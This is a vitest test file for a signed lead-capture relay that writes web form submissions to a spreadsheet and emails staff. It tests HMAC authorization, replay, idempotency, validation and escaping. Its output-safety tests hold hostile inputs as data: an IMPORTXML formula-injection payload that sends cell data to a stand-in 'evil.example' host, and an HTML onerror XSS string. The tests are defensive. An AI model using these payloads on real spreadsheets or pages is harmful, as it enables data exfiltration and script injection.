import { randomUUID } from 'node:crypto';
import { beforeEach, describe, expect, it } from 'vitest';
import { createRelayRuntime, signRelay } from './appsScriptHarness';

const SECRET = 'local-test-relay-secret-0123456789abcdef0123456789abcdef';
const props = { RELAY_SECRET: SECRET, SHEET_ID: 'local-sheet', ADMIN_EMAIL: 'admissions@example.test' };

function lead(overrides: Record<string, unknown> = {}) {
  return {
    request_id: randomUUID(),
    lead_id: randomUUID(),
    form_type: 'free_trial',
    full_name: 'Amina Yusuf',
    whatsapp: '+20 100 123 4567',
    country: 'Egypt',
    student_age: '9',
    program: 'Quran Reading',
    preferred_time: 'Evening',
    message: 'Prefers a female teacher.',
    utm_source: 'facebook',
    utm_campaign: 'quran-reading-nov',
    landing_page: 'https://www.muslimanacademy.com/en?utm_source=facebook',
    fbclid: 'IwAR0abc',
    meta_event_id: '6f1c2a5e-3b7d-4e8f-9a0b-1c2d3e4f5a6b',
    submitted_at: '2026-11-05T10:00:00.000Z',
    ...overrides,
  };
}

function signed(body: string, { secret = SECRET, ts = String(Math.floor(Date.now() / 1000)), nonce = randomUUID() } = {}) {
  return { query: { ts, nonce, sig: signRelay(secret, ts, nonce, body) }, body };
}

let relay: ReturnType<typeof createRelayRuntime>;
beforeEach(() => {
  relay = createRelayRuntime(props);
});

const HEADER = [
  'received_at', 'request_id', 'lead_id', 'form_type', 'full_name', 'whatsapp', 'country', 'student_age',
  'program', 'preferred_time', 'message', 'utm_source', 'utm_medium', 'utm_campaign', 'utm_content', 'utm_term',
  'campaign_id', 'adset_id', 'ad_id', 'campaign_name', 'adset_name', 'ad_name', 'landing_page', 'referrer', 'fbclid',
  'meta_event_id', 'submitted_at', 'email_status',
];
const column = (name: string) => HEADER.indexOf(name);

describe('signed relay: happy path', () => {
  it('appends one row with attribution and the Meta event id, then sends one escaped email', () => {
    const payload = lead();
    const { query, body } = signed(JSON.stringify(payload));
    expect(relay.doPost(query, body)).toEqual({ ok: true, result: 'appended', email: 'sent', version: 'relay-2' });

    const rows = relay.rows();
    expect(rows).toHaveLength(2);
    expect(rows[0][column('request_id')]).toBe('request_id');
    const row = rows[1];
    expect(row[column('request_id')]).toBe(payload.request_id);
    expect(row[column('lead_id')]).toBe(payload.lead_id);
    expect(row[column('utm_campaign')]).toBe('quran-reading-nov');
    expect(row[column('meta_event_id')]).toBe(payload.meta_event_id);
    expect(row[column('email_status')]).toBe('sent');
    expect(relay.state.emails).toHaveLength(1);
    expect(relay.state.emails[0].subject).toBe('New website lead: Free trial request');
  });

  it('keeps teacher-training applications as their own type', () => {
    const { query, body } = signed(JSON.stringify(lead({ form_type: 'teacher_training', student_age: '', program: 'Teacher Training', meta_event_id: '' })));
    expect(relay.doPost(query, body)).toMatchObject({ ok: true, result: 'appended' });
    expect(relay.rows()[1][column('form_type')]).toBe('teacher_training');
    expect(relay.state.emails[0].subject).toBe('New website lead: Teacher training application');
  });

  it('skips the email when no recipient is configured, and still stores the row', () => {
    relay = createRelayRuntime({ RELAY_SECRET: SECRET, SHEET_ID: 'local-sheet' });
    const { query, body } = signed(JSON.stringify(lead()));
    expect(relay.doPost(query, body)).toMatchObject({ ok: true, result: 'appended', email: 'skipped' });
    expect(relay.rows()).toHaveLength(2);
  });
});

describe('signed relay: authorization and replay', () => {
  it.each([
    ['no signature', (q: Record<string, string>) => ({ ...q, sig: '' })],
    ['a wrong secret', () => signed('{}', { secret: 'another-secret-0123456789abcdef0123456789abcdef' }).query],
    ['a tampered signature', (q: Record<string, string>) => ({ ...q, sig: q.sig.replace(/^./, (c) => (c === 'a' ? 'b' : 'a')) })],
    ['a non-numeric timestamp', (q: Record<string, string>) => ({ ...q, ts: 'yesterday' })],
    ['a malformed nonce', (q: Record<string, string>) => ({ ...q, nonce: 'abc' })],
  ])('refuses %s and writes nothing', (_label, mutate) => {
    const body = JSON.stringify(lead());
    const base = signed(body).query;
    const query = mutate(base);
    expect(relay.doPost(query, body)).toEqual({ ok: false, code: 'unauthorized' });
    expect(relay.rows()).toHaveLength(0);
    expect(relay.state.emails).toHaveLength(0);
  });

  it('refuses a body changed after signing', () => {
    const { query } = signed(JSON.stringify(lead()));
    expect(relay.doPost(query, JSON.stringify(lead({ full_name: 'Attacker' })))).toEqual({ ok: false, code: 'unauthorized' });
  });

  it.each([-301, 301])('refuses a timestamp %i seconds off', (offset) => {
    const body = JSON.stringify(lead());
    const { query } = signed(body, { ts: String(Math.floor(Date.now() / 1000) + offset) });
    expect(relay.doPost(query, body)).toEqual({ ok: false, code: 'unauthorized' });
  });

  it('refuses a replayed request (same nonce), even with a valid signature', () => {
    const body = JSON.stringify(lead());
    const request = signed(body);
    expect(relay.doPost(request.query, body)).toMatchObject({ ok: true });
    expect(relay.doPost(request.query, body)).toEqual({ ok: false, code: 'replayed' });
    expect(relay.rows()).toHaveLength(2);
  });

  it('answers not_configured, writing nothing, without a strong secret', () => {
    relay = createRelayRuntime({ RELAY_SECRET: 'short', SHEET_ID: 'local-sheet' });
    const { query, body } = signed(JSON.stringify(lead()), { secret: 'short' });
    expect(relay.doPost(query, body)).toEqual({ ok: false, code: 'not_configured' });
  });

  it('refuses GET', () => {
    expect(relay.doGet()).toEqual({ ok: false, code: 'method_not_allowed' });
    expect(relay.rows()).toHaveLength(0);
  });
});

describe('signed relay: idempotency and email at most once', () => {
  it('a retry of the same request_id (new nonce) stores no second row and sends no second email', () => {
    const body = JSON.stringify(lead());
    expect(relay.doPost(signed(body).query, body)).toMatchObject({ result: 'appended', email: 'sent' });
    expect(relay.doPost(signed(body).query, body)).toMatchObject({ ok: true, result: 'duplicate', email: 'sent' });
    expect(relay.rows()).toHaveLength(2);
    expect(relay.state.emails).toHaveLength(1);
  });

  it('a failed email keeps the row, reports success, and is retried exactly once on the next delivery', () => {
    const body = JSON.stringify(lead());
    relay.state.mailFails = true;
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: true, result: 'appended', email: 'failed', version: 'relay-2' });
    expect(relay.rows()[1][column('email_status')]).toBe('failed');

    relay.state.mailFails = false;
    expect(relay.doPost(signed(body).query, body)).toMatchObject({ result: 'duplicate', email: 'sent' });
    expect(relay.doPost(signed(body).query, body)).toMatchObject({ result: 'duplicate', email: 'sent' });
    expect(relay.state.emails).toHaveLength(1);
    expect(relay.rows()).toHaveLength(2);
  });

  it('a row left "pending" (crash during email) is never emailed again, to avoid duplicates', () => {
    const payload = lead();
    const body = JSON.stringify(payload);
    relay.doPost(signed(body).query, body);
    relay.rows()[1][column('email_status')] = 'pending';
    relay.state.emails.length = 0;
    expect(relay.doPost(signed(body).query, body)).toMatchObject({ result: 'duplicate', email: 'pending' });
    expect(relay.state.emails).toHaveLength(0);
  });

  it('different request ids from one family are separate rows', () => {
    for (const age of ['6', '9', '12']) {
      const body = JSON.stringify(lead({ student_age: age }));
      relay.doPost(signed(body).query, body);
    }
    expect(relay.rows()).toHaveLength(4);
    expect(relay.state.emails).toHaveLength(3);
  });

  it('reports busy, writing nothing, when the script lock cannot be taken (the caller retries)', () => {
    relay.state.lockBusy = true;
    const body = JSON.stringify(lead());
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: false, code: 'busy' });
    expect(relay.rows()).toHaveLength(0);
  });

  it('hides internal errors from the caller and logs them', () => {
    relay.state.failAppend = true;
    const body = JSON.stringify(lead());
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: false, code: 'internal' });
    expect(relay.state.logs.join(' ')).toContain('Service Spreadsheets failed');
  });
});

describe('signed relay: payload validation', () => {
  it.each([
    ['not JSON', '{"request_id":'],
    ['an array', '[]'],
  ])('refuses %s', (_label, body) => {
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: false, code: 'invalid_payload', ...(body === '[]' ? { field: 'body' } : {}) });
  });

  it.each([
    ['request_id', 'x'],
    ['lead_id', 'not-a-uuid'],
    ['form_type', 'newsletter'],
    ['full_name', ''],
    ['full_name', 42],
    ['whatsapp', 'x'.repeat(41)],
    ['message', 'x'.repeat(4001)],
    ['utm_source', { nested: true }],
  ])('refuses an invalid %s', (field, value) => {
    const body = JSON.stringify(lead({ [field]: value }));
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: false, code: 'invalid_payload', field });
    expect(relay.rows()).toHaveLength(0);
  });

  it('refuses a body over 16 KB before checking anything else', () => {
    const body = JSON.stringify(lead({ message: 'é'.repeat(9000) }));
    expect(relay.doPost(signed(body).query, body)).toEqual({ ok: false, code: 'invalid_request' });
  });

  it('truncates over-long attribution instead of refusing', () => {
    const body = JSON.stringify(lead({ utm_content: 'c'.repeat(3000) }));
    relay.doPost(signed(body).query, body);
    expect(relay.rows()[1][column('utm_content')]).toHaveLength(1000);
  });
});

describe('signed relay: output safety', () => {
  it.each(['=IMPORTXML("https://evil.example/?d="&A1,"//a")', '+SUM(1,2)', '-2+3', '@INDIRECT("A1")', '\t=1', '\r=1'])('neutralizes the formula %j', (value) => {
    const body = JSON.stringify(lead({ full_name: value, message: value }));
    relay.doPost(signed(body).query, body);
    const row = relay.rows()[1];
    expect(row[column('full_name')].startsWith("'")).toBe(true);
    expect(row[column('message')].startsWith("'")).toBe(true);
  });

  it('keeps ordinary text, phone numbers with +, and right-to-left text unchanged where safe', () => {
    const body = JSON.stringify(lead({ full_name: 'أمينة يوسف', whatsapp: '+20 100 123 4567' }));
    relay.doPost(signed(body).query, body);
    const row = relay.rows()[1];
    expect(row[column('full_name')]).toBe('أمينة يوسف');
    // A leading + is neutralized too (it would start a formula); the digits are preserved.
    expect(row[column('whatsapp')]).toBe("'+20 100 123 4567");
  });

  it('escapes visitor input in the HTML email and keeps the subject free of it', () => {
    const body = JSON.stringify(lead({ full_name: '<img src=x onerror=alert(1)>', message: 'a "quote" & <b>bold</b>\nnext' }));
    relay.doPost(signed(body).query, body);
    const email = relay.state.emails[0];
    expect(email.htmlBody).not.toContain('<img');
    expect(email.htmlBody).toContain('&lt;img src=x onerror=alert(1)&gt;');
    expect(email.htmlBody).toContain('a &quot;quote&quot; &amp; &lt;b&gt;bold&lt;/b&gt;<br>next');
    expect(email.subject).not.toContain('img');
  });

  it('strips control characters from cells', () => {
    const body = JSON.stringify(lead({ message: 'line\u0000one\u0007' }));
    relay.doPost(signed(body).query, body);
    expect(relay.rows()[1][column('message')]).toBe('lineone');
  });

  it('never returns exception text, secrets or row data', () => {
    const body = JSON.stringify(lead());
    const response = JSON.stringify(relay.doPost(signed(body).query, body));
    expect(response).not.toContain(SECRET);
    expect(response).not.toContain('Amina');
  });
});
